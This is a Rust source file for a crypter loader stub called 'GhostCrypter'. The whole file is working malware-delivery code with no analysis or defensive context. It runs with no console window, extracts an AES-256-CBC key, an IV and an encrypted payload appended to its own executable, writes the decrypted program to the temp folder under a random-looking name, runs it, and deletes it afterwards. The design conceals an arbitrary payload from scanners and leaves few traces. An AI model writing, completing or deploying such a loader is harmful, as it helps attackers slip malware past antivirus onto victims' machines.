// GhostCrypter loader stub — no console, decrypts embedded payload, runs it, cleans up
#![windows_subsystem = "windows"]

use aes::Aes256;
use cbc::Decryptor;
use cipher::{block_padding::Pkcs7, BlockDecryptMut, KeyIvInit};
use std::fs;
use std::path::PathBuf;
use std::process::Command;

const MAGIC: &[u8; 8] = b"GHOSTLD!";

fn main() {
    let exe_path = match std::env::current_exe() {
        Ok(p) => p,
        Err(_) => return,
    };
    let data = match fs::read(&exe_path) {
        Ok(d) => d,
        Err(_) => return,
    };

    // Find MAGIC at end-region (avoid accidental matches in header)
    let pos = match find_last(&data, MAGIC) {
        Some(p) => p + MAGIC.len(),
        None => return,
    };
    if pos + 64 + 16 > data.len() {
        return;
    }

    // Parse: key hex (64) + IV (16) + ciphertext
    let key_hex_bytes = &data[pos..pos + 64];
    let key = match hex_decode(key_hex_bytes) {
        Some(k) if k.len() == 32 => k,
        _ => return,
    };
    let iv = &data[pos + 64..pos + 80];
    let ciphertext = &data[pos + 80..];

    // Decrypt AES-256-CBC
    let decryptor = match Decryptor::<Aes256>::new_from_slices(&key, iv) {
        Ok(d) => d,
        Err(_) => return,
    };
    let mut buf = vec![0u8; ciphertext.len()];
    let plaintext = match decryptor.decrypt_padded_b2b_mut::<Pkcs7>(ciphertext, &mut buf) {
        Ok(p) => p.to_vec(),
        Err(_) => return,
    };

    // Write payload to temp with random-ish name
    let name = format!(
        "~{}.exe",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.subsec_nanos())
            .unwrap_or(0)
    );
    let tmp: PathBuf = std::env::temp_dir().join(name);
    if fs::write(&tmp, &plaintext).is_err() {
        return;
    }

    // Launch payload, wait, then delete
    if let Ok(mut child) = Command::new(&tmp).spawn() {
        let _ = child.wait();
    }
    let _ = fs::remove_file(&tmp);
}

fn find_last(haystack: &[u8], needle: &[u8]) -> Option<usize> {
    haystack
        .windows(needle.len())
        .rposition(|w| w == needle)
}

fn hex_decode(s: &[u8]) -> Option<Vec<u8>> {
    let mut out = Vec::with_capacity(s.len() / 2);
    let mut i = 0;
    while i + 1 < s.len() {
        let hi = (s[i] as char).to_digit(16)?;
        let lo = (s[i + 1] as char).to_digit(16)?;
        out.push((hi * 16 + lo) as u8);
        i += 2;
    }
    Some(out)
}
